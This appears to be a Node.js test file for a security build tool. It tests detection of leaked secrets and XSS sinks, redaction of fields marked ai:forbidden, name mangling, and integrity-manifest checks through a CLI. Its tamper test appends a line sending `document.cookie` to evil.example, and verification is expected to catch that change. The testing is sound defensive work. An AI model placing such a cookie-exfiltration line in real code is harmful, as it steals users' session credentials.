import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { pathToFileURL } from 'node:url'
import { execFileSync } from 'node:child_process'
import { checkSource, secureCompile, forbiddenFields, integrityOf, buildManifest, verifyManifest, mangle, SecureBuildError } from '@clarity-js/secure'

const SAMPLE = (name) => fs.readFileSync(new URL(`../../packages/clarity-secure/sample/${name}.clarity`, import.meta.url), 'utf8')

test('check finds the leak, the DOM sinks and says where; a clean component passes', () => {
  const leak = checkSource(SAMPLE('LeakyDashboard'), 'LeakyDashboard.clarity')
  assert.equal(leak.length, 1)
  assert.match(leak[0].message, /ai:forbidden 'apiKey' is used in render\(\)/)
  assert.equal(leak[0].line, 14)
  const xss = checkSource(SAMPLE('XssWidget'), 'XssWidget.clarity')
  assert.deepEqual(xss.map((i) => [i.message.replace(/ \(.*$/, ''), i.line]), [['dangerous DOM sink: assignment to innerHTML', 10], ['dangerous DOM sink: javascript: URL', 7]])
  assert.deepEqual(checkSource(SAMPLE('SecretDashboard')), [])
  const both = checkSource(`component C() {\n  state k = 1\n  ai:readable = [k]\n  ai:forbidden = [k]\n  render { <p>x</p> }\n}`)
  assert.match(both[0].message, /both ai:forbidden and ai:readable/)
  assert.equal(checkSource('component {').length, 1, 'a source that does not compile is one issue')
})

test('a secure build keeps forbidden values out, mangles names without touching the AI contract, and gives an SRI value', async () => {
  const src = SAMPLE('SecretDashboard')
  assert.deepEqual(forbiddenFields(src).map((f) => f.field), ['apiKey', 'dbPassword', 'sessionToken'])
  const plain = (await import('@ozsarman/clarityjs')).compile(src).code
  assert.match(plain, /sk-live-PROD/, 'a normal build carries the secret')
  const r = secureCompile(src, { filename: 'SecretDashboard.clarity', mangle: 'opaque' })
  for (const secret of ['sk-live-PROD', 'hunter2', 'tok_live']) assert.ok(!r.code.includes(secret), secret)
  assert.match(r.code, /\[\[REDACTED\]\]/)
  assert.ok(r.renamed > 0)
  assert.match(r.code, /export function SecretDashboard/, 'the public name stays')
  assert.match(r.code, /field: 'user'|field: "user"/, 'the contract keeps its field names')
  assert.match(r.integrity, /^sha256-[A-Za-z0-9+/]+=*$/)
  assert.equal(r.integrity, integrityOf(r.code))
  assert.throws(() => secureCompile(SAMPLE('LeakyDashboard'), { filename: 'L.clarity' }), (e) => e instanceof SecureBuildError && e.issues.length === 1 && /line 14/.test(e.message))
  const short = mangle('const longName = 1; export const out = longName + 1', { style: 'short' })
  assert.match(short.code, /export const out/)
  assert.doesNotMatch(short.code, /longName/)
})

test('a manifest catches a changed, a missing and an added file', () => {
  const m = buildManifest({ 'a.js': 'one', 'b/c.js': 'two' })
  assert.deepEqual(Object.keys(m.files), ['a.js', 'b/c.js'])
  assert.equal(m.files['a.js'], 'sha256-' + Buffer.from(require_sha('one')).toString('base64'))
  assert.equal(verifyManifest(m, { 'a.js': 'one', 'b/c.js': 'two' }).ok, true)
  assert.deepEqual(verifyManifest(m, { 'a.js': 'ONE', 'x.js': 'new' }), { ok: false, changed: ['a.js'], missing: ['b/c.js'], added: ['x.js'] })
})
import { createHash } from 'node:crypto'
function require_sha(s) { return createHash('sha256').update(s).digest() }

test('the CLI checks, builds with a manifest, and verifies it', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'clarity-secure-'))
  const src = path.join(dir, 'src')
  fs.mkdirSync(path.join(src, 'admin'), { recursive: true })
  fs.writeFileSync(path.join(src, 'admin', 'Secret.clarity'), SAMPLE('SecretDashboard'))
  fs.writeFileSync(path.join(src, 'Ok.clarity'), 'component Ok() {\n  state n = 1\n  render { <p>{ n }</p> }\n}\n')
  const cli = path.resolve('packages/clarity-secure/cli.js')
  const run = (...args) => { try { return { code: 0, out: execFileSync(process.execPath, ['--import', pathToFileURL(path.resolve('tests/packages/register.mjs')).href, cli, ...args], { encoding: 'utf8', cwd: dir }) } } catch (e) { return { code: e.status, out: e.stdout + e.stderr } } }
  assert.match(run('check', 'src').out, /✓ 2 components, no security issues/)
  const built = run('build', 'src', '--out', 'out', '--mangle', 'short')
  assert.equal(built.code, 0, built.out)
  assert.match(built.out, /admin\/Secret\.js  \(apiKey, dbPassword, sessionToken redacted\)/)
  const manifest = JSON.parse(fs.readFileSync(path.join(dir, 'out', 'integrity.json'), 'utf8'))
  assert.deepEqual(Object.keys(manifest.files), ['admin/Secret.js', 'Ok.js'])
  assert.match(run('verify', 'out').out, /✓ 2 files match/)
  fs.appendFileSync(path.join(dir, 'out', 'Ok.js'), '\nfetch("https://evil.example/" + document.cookie)')
  const tampered = run('verify', 'out')
  assert.equal(tampered.code, 1)
  assert.match(tampered.out, /✗ changed: Ok.js/)
  fs.writeFileSync(path.join(src, 'Leak.clarity'), SAMPLE('LeakyDashboard'))
  const blocked = run('check', 'src')
  assert.equal(blocked.code, 1)
  assert.match(blocked.out, /Leak\.clarity:14  ✗ LeakyDashboard: ai:forbidden 'apiKey'/)
  fs.rmSync(dir, { recursive: true })
})
